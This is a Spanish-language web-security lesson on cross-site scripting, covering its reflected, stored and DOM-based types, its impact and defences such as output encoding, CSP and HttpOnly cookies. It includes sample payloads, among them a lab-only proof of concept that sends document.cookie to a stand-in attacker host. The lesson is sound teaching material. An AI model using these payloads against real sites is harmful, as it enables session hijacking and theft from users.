# ⚡ Cross-Site Scripting (XSS)

<img src="../0-assets/03-xss.svg" alt="XSS" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Entender qué es XSS y por qué ocurre
- Diferenciar XSS reflejado, almacenado y basado en DOM
- Medir el impacto real de un XSS
- Prevenirlo con codificación de salida y CSP

> 📍 En **OWASP Top 10:2025**, XSS forma parte de **A05:2025 - Injection**.

---

## 📚 ¿Qué es XSS?

**XSS** es inyectar código JavaScript que se ejecuta en el **navegador de otra víctima**. Ocurre cuando la aplicación muestra entrada del usuario **sin sanitizar** dentro del HTML.

```html
<!-- La app muestra el nombre sin escapar -->
<p>Hola, NOMBRE</p>
```

Si `NOMBRE` es `<script>alert(1)</script>`, el navegador lo **ejecuta** como código, no lo muestra como texto.

Mientras la inyección SQL ataca la **base de datos**, XSS ataca al **usuario** de la aplicación.

---

## 🧬 Los tres tipos

### Reflejado

El payload va en la petición (normalmente una URL) y vuelve en la respuesta inmediata. Requiere engañar a la víctima para que abra el enlace.

```
http://app.com/buscar?q=<script>alert(document.cookie)</script>
```

### Almacenado (el más peligroso)

El payload se **guarda** en la base de datos (un comentario, un perfil) y se ejecuta en **cada** visitante que vea esa página. No requiere enlace: la víctima solo navega.

### Basado en DOM

El JavaScript del lado cliente procesa entrada insegura (por ejemplo `location.hash`) y la escribe en la página sin pasar por el servidor.

---

## 💥 El impacto real

Un `alert(1)` solo demuestra el fallo. El impacto verdadero:

- **Robo de sesión**: `document.cookie` enviado al atacante → suplantación.
- **Keylogging** y captura de formularios.
- **Acciones en nombre de la víctima**: cambiar su correo, hacer transferencias.
- **Defacement** y phishing dentro del sitio legítimo.

```javascript
// Prueba de concepto de robo de cookie (solo en laboratorio)
<script>new Image().src='http://atacante/c?'+document.cookie</script>
```

> ⚠️ Demuestra el impacto con una prueba de concepto **controlada**; nunca robes sesiones reales fuera de un laboratorio autorizado.

---

## 🛡️ Prevención

| Defensa | Qué hace |
| --- | --- |
| **Codificar la salida** | Escapar `<`, `>`, `&`, `"` según el contexto (HTML, atributo, JS) |
| **Content Security Policy (CSP)** | Cabecera que restringe de dónde se carga y ejecuta el script |
| **Cookies `HttpOnly`** | JavaScript no puede leer la cookie de sesión |
| **Sanitizar HTML** | Librerías como DOMPurify para contenido enriquecido |
| **Frameworks modernos** | React, Angular escapan por defecto (si no usas `dangerouslySetInnerHTML`) |

La clave: **codificar según el contexto** donde se inserta el dato. No es lo mismo dentro de HTML que dentro de un atributo o de JavaScript.

---

## ✅ Comprueba que entendiste

1. ¿Por qué el XSS almacenado es más peligroso que el reflejado?
2. ¿A quién ataca XSS, frente a la inyección SQL?
3. ¿Qué hace `HttpOnly` y por qué mitiga el robo de sesión?

[← Inyección SQL](02-inyeccion-sql.md) · [Siguiente: Fallos de autenticación →](04-fallos-autenticacion.md)